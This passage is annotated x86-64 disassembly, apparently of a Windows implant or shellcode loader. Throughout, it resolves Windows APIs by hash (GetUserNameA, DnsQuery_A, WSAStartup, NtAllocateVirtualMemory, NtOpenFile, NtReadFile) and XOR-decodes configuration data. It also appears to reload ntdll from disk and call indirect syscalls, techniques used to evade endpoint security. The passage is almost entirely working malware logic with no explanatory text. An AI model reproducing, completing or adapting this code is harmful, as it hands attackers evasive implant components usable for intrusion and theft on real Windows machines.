    mov rcx, qword ptr [rsp + 0x4c0]
.L2b83:
    jmp .L2708
.L2b88:
    xor r8d, r8d
.L2b8b:
    lea rdx, [rsp + 0x60]
.L2b90:
    mov rcx, r12
.L2b93:
    mov byte ptr [rsp + 0x68], 0
.L2b98:
    movabs rax, 0x3233697061766461   /* literal "advapi32" */
.L2ba2:
    mov qword ptr [rsp + 0x60], rax
.L2ba7:
    call .Le50
.L2bac:
    mov qword ptr [rsp + 0x218], rax
.L2bb4:
    mov r8, rax
.L2bb7:
    test rax, rax
.L2bba:
    je .L2700
.L2bc0:
    mov rcx, r12
.L2bc3:
    mov edx, 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L2bc8:
    call .Lfc0
.L2bcd:
    xor ecx, ecx
.L2bcf:
    mov edx, 0x104
.L2bd4:
    mov qword ptr [rsp + 0x230], rax
.L2bdc:
    call .L1d50
.L2be1:
    mov dword ptr [rsp + 0x38], 0x104
.L2be9:
    lea rdx, [rsp + 0x38]
.L2bee:
    mov qword ptr [rsp + 0x4c0], rax
.L2bf6:
    mov rcx, rax
.L2bf9:
    call qword ptr [rsp + 0x230]
.L2c00:
    jmp .L2700
.L2c05:
    xor r8d, r8d
.L2c08:
    mov eax, 0x6970
.L2c0d:
    lea rdx, [rsp + 0x60]
.L2c12:
    mov rcx, r12
.L2c15:
    mov dword ptr [rsp + 0x60], 0x61736e64   /* literal "dnsa" */
.L2c1d:
    mov word ptr [rsp + 0x64], ax
.L2c22:
    mov byte ptr [rsp + 0x66], 0
.L2c27:
    call .Le50
.L2c2c:
    mov edx, 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L2c31:
    mov rcx, r12
.L2c34:
    mov r8, rax
.L2c37:
    mov qword ptr [rsp + 0x228], rax
.L2c3f:
    call .Lfc0
.L2c44:
    mov r8, qword ptr [rsp + 0x228]
.L2c4c:
    mov edx, 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L2c51:
    mov rcx, r12
.L2c54:
    mov qword ptr [rsp + 0x258], rax
.L2c5c:
    call .Lfc0
.L2c61:
    cmp dword ptr [rbx + 8], 6
.L2c65:
    mov r8, qword ptr [rbx + 0x10]
.L2c69:
    mov rcx, r12
.L2c6c:
    mov qword ptr [rsp + 0x260], rax
.L2c74:
    mov edx, 5
.L2c79:
    mov eax, 0x10
.L2c7e:
    cmove edx, eax
.L2c81:
    call .Lee0
.L2c86:
    mov qword ptr [rsp + 0x4c0], rax
.L2c8e:
    mov rcx, rax
.L2c91:
    jmp .L2708
.L2c96:
    mov edx, 0x3233
.L2c9b:
    xor r8d, r8d
.L2c9e:
    mov rcx, r12
.L2ca1:
    mov byte ptr [rsp + 0x3e], 0
.L2ca6:
    mov word ptr [rsp + 0x3c], dx
.L2cab:
    lea rdx, [rsp + 0x38]
.L2cb0:
    mov dword ptr [rsp + 0x38], 0x5f327377   /* literal "ws2_" */
.L2cb8:
    call .Le50
.L2cbd:
    mov edx, 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L2cc2:
    mov rcx, r12
.L2cc5:
    mov r8, rax
.L2cc8:
    mov qword ptr [rsp + 0x220], rax
.L2cd0:
    call .Lfc0
.L2cd5:
    mov r8, qword ptr [rsp + 0x220]
.L2cdd:
    mov edx, 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L2ce2:
    mov rcx, r12
.L2ce5:
    mov qword ptr [rsp + 0x238], rax
.L2ced:
    call .Lfc0
.L2cf2:
    mov r8, qword ptr [rsp + 0x220]
.L2cfa:
    mov edx, 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L2cff:
    mov rcx, r12
.L2d02:
    mov qword ptr [rsp + 0x240], rax
.L2d0a:
    call .Lfc0
.L2d0f:
    mov r8, qword ptr [rsp + 0x220]
.L2d17:
    mov edx, 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L2d1c:
    mov rcx, r12
.L2d1f:
    mov qword ptr [rsp + 0x248], rax
.L2d27:
    call .Lfc0
.L2d2c:
    lea rdx, [rsp + 0x60]
.L2d31:
    mov ecx, 0x202
.L2d36:
    mov qword ptr [rsp + 0x250], rax
.L2d3e:
    call qword ptr [rsp + 0x238]
.L2d45:
    test eax, eax
.L2d47:
    jne short .L2d8c
.L2d49:
    mov rcx, qword ptr [rbx + 0x10]
.L2d4d:
    call qword ptr [rsp + 0x248]
.L2d54:
    test rax, rax
.L2d57:
    je short .L2d8c
.L2d59:
    mov rax, qword ptr [rax + 0x18]
.L2d5d:
    mov rax, qword ptr [rax]
.L2d60:
    test rax, rax
.L2d63:
    je short .L2d8c
.L2d65:
    mov ecx, dword ptr [rax]
.L2d67:
    call qword ptr [rsp + 0x250]
.L2d6e:
    mov rcx, rax
.L2d71:
    mov r13, rax
.L2d74:
    call .L2ff0
.L2d79:
    mov rcx, r13
.L2d7c:
    mov rdx, rax
.L2d7f:
    call .L1d50
.L2d84:
    mov qword ptr [rsp + 0x4c0], rax
.L2d8c:
    call qword ptr [rsp + 0x240]
.L2d93:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2d9b:
    jmp .L2708
.L2da0:
    push r13
.L2da2:
    mov r13, r9
.L2da5:
    push r12
.L2da7:
    push rbp
.L2da8:
    mov rbp, r8
.L2dab:
    push rdi
.L2dac:
    push rsi
.L2dad:
    push rbx
.L2dae:
    mov rbx, rdx
.L2db1:
    sub rsp, 0x58
.L2db5:
    mov r12, qword ptr [rsp + 0xb0]
.L2dbd:
    mov rdi, qword ptr [rsp + 0xb8]
.L2dc5:
    mov eax, dword ptr [r12 + 0x308]
.L2dcd:
    test eax, eax
.L2dcf:
    jne short .L2df0
.L2dd1:
    cmp qword ptr [rbx], 0
.L2dd5:
    je .L2e90
.L2ddb:
    add rsp, 0x58
.L2ddf:
    pop rbx
.L2de0:
    pop rsi
.L2de1:
    pop rdi
.L2de2:
    pop rbp
.L2de3:
    pop r12
.L2de5:
    pop r13
.L2de7:
    ret
.L2de8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2df0:
    mov rdx, qword ptr [r12 + 0x310]
.L2df8:
    mov rsi, rcx
.L2dfb:
    mov r8d, 1
.L2e01:
    mov rcx, r12
.L2e04:
    call .Le50
.L2e09:
    mov qword ptr [rsi], rax
.L2e0c:
    mov rdx, rax
.L2e0f:
    movsxd rax, dword ptr [rax + 0x3c]
.L2e13:
    add rax, rdx
.L2e16:
    mov ecx, dword ptr [rax + 0x50]
.L2e19:
    mov r10d, dword ptr [rax + 0x2c]
.L2e1d:
    mov eax, dword ptr [rax + 0x1c]
.L2e20:
    mov qword ptr [rdi + 0x68], r10
.L2e24:
    mov rdx, rcx
.L2e27:
    mov qword ptr [rdi + 0x60], rax
.L2e2b:
    mov qword ptr [rdi + 0x58], rcx
.L2e2f:
    mov qword ptr [rsp + 0x48], rcx
.L2e34:
    mov rcx, qword ptr [rsi]
.L2e37:
    call .L1d50
.L2e3c:
    mov qword ptr [rdi + 0x50], rax
.L2e40:
    mov rax, qword ptr [rsi]
.L2e43:
    test rax, rax
.L2e46:
    je short .L2dd1
.L2e48:
    mov qword ptr [rdi + 0x48], rax
.L2e4c:
    lea rax, [rsp + 0x44]
.L2e51:
    mov r8, rsi
.L2e54:
    mov rcx, r12
.L2e57:
    mov qword ptr [rsp + 0x28], rax
.L2e5c:
    lea r9, [rsp + 0x48]
.L2e61:
    mov rdx, 0xffffffffffffffff
.L2e68:
    mov dword ptr [rsp + 0x20], 4
.L2e70:
    mov dword ptr [rsp + 0x44], 0
.L2e78:
    call .L39e0
.L2e7d:
    test eax, eax
.L2e7f:
    jne short .L2e90
.L2e81:
    mov rax, qword ptr [rsi]
.L2e84:
    mov qword ptr [rbx], rax
.L2e87:
    test rax, rax
.L2e8a:
    jne .L2ddb
.L2e90:
    mov r8, qword ptr [r12]
.L2e94:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L2e99:
    mov rcx, r12
.L2e9c:
    call .Lfc0
.L2ea1:
    xor edx, edx
.L2ea3:
    mov r8d, 1
.L2ea9:
    mov qword ptr [r12 + 0x160], rax
.L2eb1:
    mov rcx, rax
.L2eb4:
    call .L1870
.L2eb9:
    mov rcx, qword ptr [r12 + 0x160]
.L2ec1:
    mov word ptr [r12 + 0x168], ax
.L2eca:
    call .L14a0
.L2ecf:
    xor r9d, r9d
.L2ed2:
    mov r8, rbp
.L2ed5:
    mov rcx, r12
.L2ed8:
    mov qword ptr [r12 + 0x170], rax
.L2ee0:
    mov rdx, 0xffffffffffffffff
.L2ee7:
    mov dword ptr [rsp + 0x30], 4
.L2eef:
    mov dword ptr [rsp + 0x28], 0x3000
.L2ef7:
    mov qword ptr [rsp + 0x20], r13
.L2efc:
    call .L35b0
.L2f01:
    test eax, eax
.L2f03:
    jne .L2ddb
.L2f09:
    mov rax, qword ptr [rbp]
.L2f0d:
    mov qword ptr [rbx], rax
.L2f10:
    add rsp, 0x58
.L2f14:
    pop rbx
.L2f15:
    pop rsi
.L2f16:
    pop rdi
.L2f17:
    pop rbp
.L2f18:
    pop r12
.L2f1a:
    pop r13
.L2f1c:
    ret
.L2f1d:
    nop
.L2f1e:
    nop
.L2f1f:
    nop
.L2f20:
    xor r8d, r8d
.L2f23:
    test rcx, rcx
.L2f26:
    je short .L2f64
.L2f28:
    movzx edx, byte ptr [rcx]
.L2f2b:
    lea r9, [rcx + 1]
.L2f2f:
    test dl, dl
.L2f31:
    je short .L2f64
.L2f33:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2f38:
    mov ecx, edx
.L2f3a:
    mov eax, edx
.L2f3c:
    sar dl, 3
.L2f3f:
    add r9, 1
.L2f43:
    sar al, 6
.L2f46:
    and ecx, 0xf
.L2f49:
    and edx, 8
.L2f4c:
    shl r8, 4
.L2f50:
    add eax, ecx
.L2f52:
    or edx, eax
.L2f54:
    movsx rax, dl
.L2f58:
    movzx edx, byte ptr [r9 - 1]
.L2f5d:
    or r8, rax
.L2f60:
    test dl, dl
.L2f62:
    jne short .L2f38
.L2f64:
    mov rax, r8
.L2f67:
    ret
.L2f68:
    nop
.L2f69:
    nop
.L2f6a:
    nop
.L2f6b:
    nop
.L2f6c:
    nop
.L2f6d:
    nop
.L2f6e:
    nop
.L2f6f:
    nop
.L2f70:
    test rcx, rcx
.L2f73:
    je short .L2fa0
.L2f75:
    test rdx, rdx
.L2f78:
    je short .L2fa0
.L2f7a:
    xor r9d, r9d
.L2f7d:
    test r8, r8
.L2f80:
    je short .L2f9a
.L2f82:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2f88:
    movzx eax, byte ptr [rdx + r9]
.L2f8d:
    mov byte ptr [rcx + r9], al
.L2f91:
    add r9, 1
.L2f95:
    cmp r8, r9
.L2f98:
    jne short .L2f88
.L2f9a:
    mov rax, rcx
.L2f9d:
    ret
.L2f9e:
    .byte 0x66,0x90   /* nop */
.L2fa0:
    xor eax, eax
.L2fa2:
    ret
.L2fa3:
    nop
.L2fa4:
    nop
.L2fa5:
    nop
.L2fa6:
    nop
.L2fa7:
    nop
.L2fa8:
    nop
.L2fa9:
    nop
.L2faa:
    nop
.L2fab:
    nop
.L2fac:
    nop
.L2fad:
    nop
.L2fae:
    nop
.L2faf:
    nop
.L2fb0:
    test rcx, rcx
.L2fb3:
    je short .L2fe0
.L2fb5:
    test rdx, rdx
.L2fb8:
    je short .L2fe0
.L2fba:
    xor eax, eax
.L2fbc:
    jmp short .L2fc9
.L2fbe:
    .byte 0x66,0x90   /* nop */
.L2fc0:
    add rax, 1
.L2fc4:
    cmp r8b, r9b
.L2fc7:
    jne short .L2fe8
.L2fc9:
    movzx r8d, byte ptr [rcx + rax]
.L2fce:
    movzx r9d, byte ptr [rdx + rax]
.L2fd3:
    test r8b, r8b
.L2fd6:
    jne short .L2fc0
.L2fd8:
    movzx eax, r9b
.L2fdc:
    neg eax
.L2fde:
    ret
.L2fdf:
    nop
.L2fe0:
    xor eax, eax
.L2fe2:
    ret
.L2fe3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2fe8:
    movzx eax, r8b
.L2fec:
    sub eax, r9d
.L2fef:
    ret
.L2ff0:
    xor eax, eax
.L2ff2:
    test rcx, rcx
.L2ff5:
    je short .L3010
.L2ff7:
    cmp byte ptr [rcx], 0
.L2ffa:
    je short .L3018
.L2ffc:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L3000:
    add rax, 1
.L3004:
    cmp byte ptr [rcx + rax], 0
.L3008:
    jne short .L3000
.L300a:
    ret
.L300b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3010:
    ret
.L3011:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L3018:
    ret
.L3019:
    nop
.L301a:
    nop
.L301b:
    nop
.L301c:
    nop
.L301d:
    nop
.L301e:
    nop
.L301f:
    nop
.L3020:
    test rcx, rcx
.L3023:
    je short .L3070
.L3025:
    test rdx, rdx
.L3028:
    je short .L3070
.L302a:
    movzx r9d, byte ptr [rdx]
.L302e:
    mov rax, rcx
.L3031:
    test r9b, r9b
.L3034:
    jne short .L3044
.L3036:
    jmp short .L306f
.L3038:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3040:
    add rcx, 1
.L3044:
    movzx eax, byte ptr [rcx]
.L3047:
    test al, al
.L3049:
    je short .L3070
.L304b:
    cmp r9b, al
.L304e:
    jne short .L3040
.L3050:
    mov r8d, r9d
.L3053:
    xor eax, eax
.L3055:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3058:
    cmp byte ptr [rcx + rax], r8b
.L305c:
    jne short .L3040
.L305e:
    add rax, 1
.L3062:
    movzx r8d, byte ptr [rdx + rax]
.L3067:
    test r8b, r8b
.L306a:
    jne short .L3058
.L306c:
    mov rax, rcx
.L306f:
    ret
.L3070:
    xor eax, eax
.L3072:
    ret
.L3073:
    nop
.L3074:
    nop
.L3075:
    nop
.L3076:
    nop
.L3077:
    nop
.L3078:
    nop
.L3079:
    nop
.L307a:
    nop
.L307b:
    nop
.L307c:
    nop
.L307d:
    nop
.L307e:
    nop
.L307f:
    nop
.L3080:
    test rcx, rcx
.L3083:
    je short .L3090
.L3085:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x30a0 */
.L308a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3090:
    xor eax, eax
.L3092:
    ret
.L3093:
    nop
.L3094:
    nop
.L3095:
    nop
.L3096:
    nop
.L3097:
    nop
.L3098:
    nop
.L3099:
    nop
.L309a:
    nop
.L309b:
    nop
.L309c:
    nop
.L309d:
    nop
.L309e:
    nop
.L309f:
    nop
.L30a0:
    cmp word ptr [rcx], 0
.L30a4:
    je short .L30ef
.L30a6:
    xor eax, eax
.L30a8:
    jmp short .L30d3
.L30aa:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L30b0:
    cmp word ptr [rcx + rax*2 + 4], 0
.L30b6:
    lea r8, [rax + 2]
.L30ba:
    je short .L30df
.L30bc:
    cmp word ptr [rcx + rax*2 + 6], 0
.L30c2:
    lea r8, [rax + 3]
.L30c6:
    je short .L30df
.L30c8:
    add rax, 4
.L30cc:
    cmp word ptr [rcx + rax*2], 0
.L30d1:
    je short .L30e8
.L30d3:
    cmp word ptr [rcx + rax*2 + 2], 0
.L30d9:
    lea r8, [rax + 1]
.L30dd:
    jne short .L30b0
.L30df:
    mov rax, r8
.L30e2:
    ret
.L30e3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L30e8:
    mov r8, rax
.L30eb:
    mov rax, r8
.L30ee:
    ret
.L30ef:
    xor r8d, r8d
.L30f2:
    jmp short .L30df
.L30f4:
    nop
.L30f5:
    nop
.L30f6:
    nop
.L30f7:
    nop
.L30f8:
    nop
.L30f9:
    nop
.L30fa:
    nop
.L30fb:
    nop
.L30fc:
    nop
.L30fd:
    nop
.L30fe:
    nop
.L30ff:
    nop
.L3100:
    push rbp
.L3101:
    mov edx, 0x7718dab0   /* API hash 0x7718dab0 -> NtOpenFile */
.L3106:
    mov rbp, rsp
.L3109:
    push rbx
.L310a:
    mov rbx, rcx
.L310d:
    and rsp, 0xfffffffffffffff0
.L3111:
    sub rsp, 0x40
.L3115:
    mov r8, qword ptr [rcx]
.L3118:
    call .Lfc0
.L311d:
    mov r8d, 1
.L3123:
    xor edx, edx
.L3125:
    mov qword ptr [rbx + 0x190], rax
.L312c:
    mov rcx, rax
.L312f:
    call .L1870
.L3134:
    mov rcx, qword ptr [rbx + 0x190]
.L313b:
    mov word ptr [rbx + 0x198], ax
.L3142:
    call .L14a0
.L3147:
    mov r8, qword ptr [rbx]
.L314a:
    mov edx, 0xedc557cd   /* API hash 0xedc557cd -> NtReadFile */
.L314f:
    mov rcx, rbx
.L3152:
    mov qword ptr [rbx + 0x1a0], rax
.L3159:
    call .Lfc0
.L315e:
    mov r8d, 1
.L3164:
    xor edx, edx
.L3166:
    mov qword ptr [rbx + 0x1a8], rax
.L316d:
    mov rcx, rax
.L3170:
    call .L1870
.L3175:
    mov rcx, qword ptr [rbx + 0x1a8]
.L317c:
    mov word ptr [rbx + 0x1b0], ax
.L3183:
    call .L14a0
.L3188:
    mov r8d, 1
.L318e:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L3193:
    xor ecx, ecx
.L3195:
    mov qword ptr [rbx + 0x1b8], rax
.L319c:
    mov qword ptr [rsp + 0x30], 0
.L31a5:
    mov qword ptr [rsp + 0x38], 0
.L31ae:
    call .L1180
.L31b3:
    mov rcx, rax
.L31b6:
    mov qword ptr [rsp + 0x38], rax
.L31bb:
    call .L3080
.L31c0:
    lea r9, [rsp + 0x30]
.L31c5:
    xor r8d, r8d
.L31c8:
    xor edx, edx
.L31ca:
    add eax, eax
.L31cc:
    mov ecx, 1
.L31d1:
    mov word ptr [rsp + 0x30], ax
.L31d6:
    add eax, 2
.L31d9:
    mov word ptr [rsp + 0x32], ax
.L31de:
    lea rax, [rbx + 0x10]
.L31e2:
    mov qword ptr [rsp + 0x20], rax
.L31e7:
    call qword ptr [rbx + 0xe0]
.L31ed:
    mov r8d, 1
.L31f3:
    mov edx, 0x56c944ae   /* module-name hash 0x56c944ae -> ntdll.dll */
.L31f8:
    xor ecx, ecx
.L31fa:
    call .L1180
.L31ff:
    mov rdx, qword ptr [rbx]
.L3202:
    mov rcx, rbx
.L3205:
    mov r8, rax
.L3208:
    call .L1910
.L320d:
    movzx r9d, word ptr [rbx + 0x180]
.L3215:
    test r9w, r9w
.L3219:
    jne short .L3288
.L321b:
    xor r8d, r8d
.L321e:
    xor edx, edx
.L3220:
    mov rcx, 0xffffffffffffffff
.L3227:
    call qword ptr [rbx + 0x178]
.L322d:
    mov r8d, 1
.L3233:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L3238:
    xor ecx, ecx
.L323a:
    call .L1180
.L323f:
    mov rdx, qword ptr [rbx + 8]
.L3243:
    mov rcx, rbx
.L3246:
    mov r8, rax
.L3249:
    call .L1910
.L324e:
    mov rdx, qword ptr [rbx + 0x10]
.L3252:
    mov r8, qword ptr [rsp + 0x38]
.L3257:
    mov rcx, rbx
.L325a:
    call .L1910
.L325f:
    movzx r9d, word ptr [rbx + 0x180]
.L3267:
    test r9w, r9w
.L326b:
    jne short .L32b0
.L326d:
    xor r8d, r8d
.L3270:
    xor edx, edx
.L3272:
    mov rcx, 0xffffffffffffffff
.L3279:
    call qword ptr [rbx + 0x178]
.L327f:
    mov rbx, qword ptr [rbp - 8]
.L3283:
    leave
.L3284:
    ret
.L3285:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3288:
    mov rax, qword ptr [rbx + 0x188]
.L328f:
    xor r8d, r8d
.L3292:
    xor edx, edx
.L3294:
    mov rcx, 0xffffffffffffffff
.L329b:
    mov qword ptr [rsp + 0x20], rax
.L32a0:
    call .L41
.L32a5:
    jmp short .L322d
.L32a7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L32b0:
    mov rax, qword ptr [rbx + 0x188]
.L32b7:
    xor r8d, r8d
.L32ba:
    xor edx, edx
.L32bc:
    mov rcx, 0xffffffffffffffff
.L32c3:
    mov qword ptr [rsp + 0x20], rax
.L32c8:
    call .L41
.L32cd:
    mov rbx, qword ptr [rbp - 8]
.L32d1:
    leave
.L32d2:
    ret
.L32d3:
    nop
.L32d4:
    nop
.L32d5:
    nop
.L32d6:
    nop
.L32d7:
    nop
.L32d8:
    nop
.L32d9:
    nop
.L32da:
    nop
.L32db:
    nop
.L32dc:
    nop
.L32dd:
    nop
.L32de:
    nop
.L32df:
    nop
.L32e0:
    push r12
.L32e2:
    push rsi
.L32e3:
    mov rsi, rcx
.L32e6:
    xor ecx, ecx
.L32e8:
    push rbx
.L32e9:
    mov rbx, rdx
.L32ec:
    mov edx, 0x44
.L32f1:
    sub rsp, 0x20
.L32f5:
    call .L1d50
.L32fa:
    mov edx, dword ptr [rbx + 0xc]
.L32fd:
    mov r12, rax
.L3300:
    mov rax, qword ptr [rbx]
.L3303:
    mov qword ptr [r12], rax
.L3307:
    mov eax, dword ptr [rbx + 8]
.L330a:
    mov dword ptr [r12 + 0xc], edx
.L330f:
    mov dword ptr [r12 + 8], eax
.L3314:
    test edx, edx
.L3316:
    jne .L34a0
.L331c:
    mov edx, 0x11
.L3321:
    add rbx, rdx
.L3324:
    mov eax, dword ptr [rbx]
.L3326:
    mov edx, dword ptr [rbx + 8]
.L3329:
    mov dword ptr [r12 + 0x18], eax
.L332e:
    mov eax, dword ptr [rbx + 4]
.L3331:
    mov dword ptr [r12 + 0x20], edx
.L3336:
    mov dword ptr [r12 + 0x1c], eax
.L333b:
    test edx, edx
.L333d:
    jne short .L33a0
.L333f:
    mov ecx, 0xd
.L3344:
    add rbx, rcx
.L3347:
    mov edx, dword ptr [rbx]
.L3349:
    mov dword ptr [r12 + 0x2c], edx
.L334e:
    test edx, edx
.L3350:
    jne short .L33c9
.L3352:
    mov ecx, 5
.L3357:
    add rbx, rcx
.L335a:
    mov edx, dword ptr [rbx]
.L335c:
    mov dword ptr [r12 + 0x38], edx
.L3361:
    test edx, edx
.L3363:
    jne .L3432
.L3369:
    movzx edx, byte ptr [rbx + 5]
.L336d:
    mov dword ptr [rsi + 0x308], edx
.L3373:
    test edx, edx
.L3375:
    je short .L338c
.L3377:
    mov eax, 6
.L337c:
    lea rcx, [rbx + rax]
.L3380:
    call .L1d50
.L3385:
    mov qword ptr [rsi + 0x310], rax
.L338c:
    add rsp, 0x20
.L3390:
    mov rax, r12
.L3393:
    pop rbx
.L3394:
    pop rsi
.L3395:
    pop r12
.L3397:
    ret
.L3398:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L33a0:
    lea rcx, [rbx + 0xc]
.L33a4:
    call .L1d50
.L33a9:
    mov ecx, dword ptr [r12 + 0x20]
.L33ae:
    mov qword ptr [r12 + 0x24], rax
.L33b3:
    test ecx, ecx
.L33b5:
    je short .L333f
.L33b7:
    add rcx, 0xc
.L33bb:
    add rbx, rcx
.L33be:
    mov edx, dword ptr [rbx]
.L33c0:
    mov dword ptr [r12 + 0x2c], edx
.L33c5:
    test edx, edx
.L33c7:
    je short .L3352
.L33c9:
    lea rcx, [rbx + 4]
.L33cd:
    call .L1d50
.L33d2:
    mov qword ptr [r12 + 0x30], rax
.L33d7:
    mov rdx, rax
.L33da:
    mov eax, dword ptr [r12 + 0x2c]
.L33df:
    test eax, eax
.L33e1:
    je short .L33fd
.L33e3:
    xor ecx, ecx
.L33e5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L33e8:
    xor byte ptr [rdx + rcx], al
.L33eb:
    mov eax, dword ptr [r12 + 0x2c]
.L33f0:
    add rcx, 1
.L33f4:
    mov rdx, qword ptr [r12 + 0x30]
.L33f9:
    cmp eax, ecx
.L33fb:
    ja short .L33e8
.L33fd:
    mov rcx, rsi
.L3400:
    xor r8d, r8d
.L3403:
    call .Le50
.L3408:
    mov ecx, dword ptr [r12 + 0x2c]
.L340d:
    mov qword ptr [rsi + 0x210], rax
.L3414:
    test ecx, ecx
.L3416:
    je .L3352
.L341c:
    add rcx, 4
.L3420:
    add rbx, rcx
.L3423:
    mov edx, dword ptr [rbx]
.L3425:
    mov dword ptr [r12 + 0x38], edx
.L342a:
    test edx, edx
.L342c:
    je .L3369
.L3432:
    lea rcx, [rbx + 4]
.L3436:
    call .L1d50
.L343b:
    mov qword ptr [r12 + 0x3c], rax
.L3440:
    mov rdx, rax
.L3443:
    mov eax, dword ptr [r12 + 0x38]
.L3448:
    test eax, eax
.L344a:
    je short .L3465
.L344c:
    xor ecx, ecx
.L344e:
    .byte 0x66,0x90   /* nop */
.L3450:
    xor byte ptr [rdx + rcx], al
.L3453:
    mov eax, dword ptr [r12 + 0x38]
.L3458:
    add rcx, 1
.L345c:
    mov rdx, qword ptr [r12 + 0x3c]
.L3461:
    cmp eax, ecx
.L3463:
    ja short .L3450
.L3465:
    mov rcx, rsi
.L3468:
    call .Lbd0
.L346d:
    mov eax, dword ptr [r12 + 0x38]
.L3472:
    test eax, eax
.L3474:
    je .L3369
.L347a:
    movzx edx, byte ptr [rbx + rax + 4]
.L347f:
    add rax, 5
.L3483:
    mov dword ptr [rsi + 0x308], edx
.L3489:
    test edx, edx
.L348b:
    jne .L337c
.L3491:
    add rsp, 0x20
.L3495:
    mov rax, r12
.L3498:
    pop rbx
.L3499:
    pop rsi
.L349a:
    pop r12
.L349c:
    ret
.L349d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L34a0:
    lea rcx, [rbx + 0x10]
.L34a4:
    call .L1d50
.L34a9:
    mov edx, dword ptr [r12 + 0xc]
.L34ae:
    mov qword ptr [r12 + 0x10], rax
.L34b3:
    test edx, edx
.L34b5:
    je .L331c
.L34bb:
    add rdx, 0x10
.L34bf:
    jmp .L3321
.L34c4:
    nop
.L34c5:
    nop
.L34c6:
    nop
.L34c7:
    nop
.L34c8:
    nop
.L34c9:
    nop
.L34ca:
    nop
.L34cb:
    nop
.L34cc:
    nop
.L34cd:
    nop
.L34ce:
    nop
.L34cf:
    nop
.L34d0:
    mov r8d, ecx
.L34d3:
    movsx ecx, dl
.L34d6:
    add ecx, r8d
.L34d9:
    mov eax, ecx
.L34db:
    shr eax, 8
.L34de:
    add eax, ecx
.L34e0:
    mov ecx, eax
.L34e2:
    shl ecx, 7
.L34e5:
    xor eax, ecx
.L34e7:
    ret
.L34e8:
    nop
.L34e9:
    nop
.L34ea:
    nop
.L34eb:
    nop
.L34ec:
    nop
.L34ed:
    nop
.L34ee:
    nop
.L34ef:
    nop
.L34f0:
    mov r8d, ecx
.L34f3:
    movzx ecx, dl
.L34f6:
    add ecx, r8d
.L34f9:
    mov eax, ecx
.L34fb:
    shr eax, 8
.L34fe:
    add eax, ecx
.L3500:
    mov ecx, eax
.L3502:
    shl ecx, 7
.L3505:
    xor eax, ecx
.L3507:
    ret
.L3508:
    nop
.L3509:
    nop
.L350a:
    nop
.L350b:
    nop
.L350c:
    nop
.L350d:
    nop
.L350e:
    nop
.L350f:
    nop
.L3510:
    push rbp
.L3511:
    mov rbp, rsp
.L3514:
    push r13
.L3516:
    mov r13, r8
.L3519:
    push r12
.L351b:
    mov r12, rdx
.L351e:
    push rbx
.L351f:
    mov rbx, rcx
.L3522:
    and rsp, 0xfffffffffffffff0
.L3526:
    sub rsp, 0xa0
.L352d:
    mov rax, qword ptr [rcx + 0x130]
.L3534:
    mov qword ptr [rsp + 0x40], rdx
.L3539:
    lea rdx, [rsp + 0x30]
.L353e:
    mov qword ptr [rsp + 0x48], r8
.L3543:
    lea r8, [rsp + 0x2c]
.L3548:
    mov dword ptr [rsp + 0x2c], 0
.L3550:
    mov qword ptr [rsp + 0x30], rax
.L3555:
    mov qword ptr [rsp + 0x38], 2
.L355e:
    call .L1ec0
.L3563:
    mov edx, dword ptr [rsp + 0x2c]
.L3567:
    test edx, edx
.L3569:
    jne short .L3585
.L356b:
    movzx r8d, word ptr [rbx + 0x138]
.L3573:
    test r8w, r8w
.L3577:
    jne short .L3590
.L3579:
    mov rdx, r13
.L357c:
    mov rcx, r12
.L357f:
    call qword ptr [rbx + 0x130]
.L3585:
    lea rsp, [rbp - 0x18]
.L3589:
    pop rbx
.L358a:
    pop r12
.L358c:
    pop r13
.L358e:
    pop rbp
.L358f:
    ret
.L3590:
    mov r9, qword ptr [rbx + 0x140]
.L3597:
    mov rdx, r13
.L359a:
    mov rcx, r12
.L359d:
    call .L4d
.L35a2:
    lea rsp, [rbp - 0x18]
.L35a6:
    pop rbx
.L35a7:
    pop r12
.L35a9:
    pop r13
.L35ab:
    pop rbp
.L35ac:
    ret
.L35ad:
    nop
.L35ae:
    nop
.L35af:
    nop
.L35b0:
    push rbp
.L35b1:
    mov rbp, rsp
.L35b4:
    push r13
.L35b6:
    mov r13, r8
.L35b9:
    push r12
.L35bb:
    mov r12, rdx
.L35be:
    push rdi
.L35bf:
    push rsi
.L35c0:
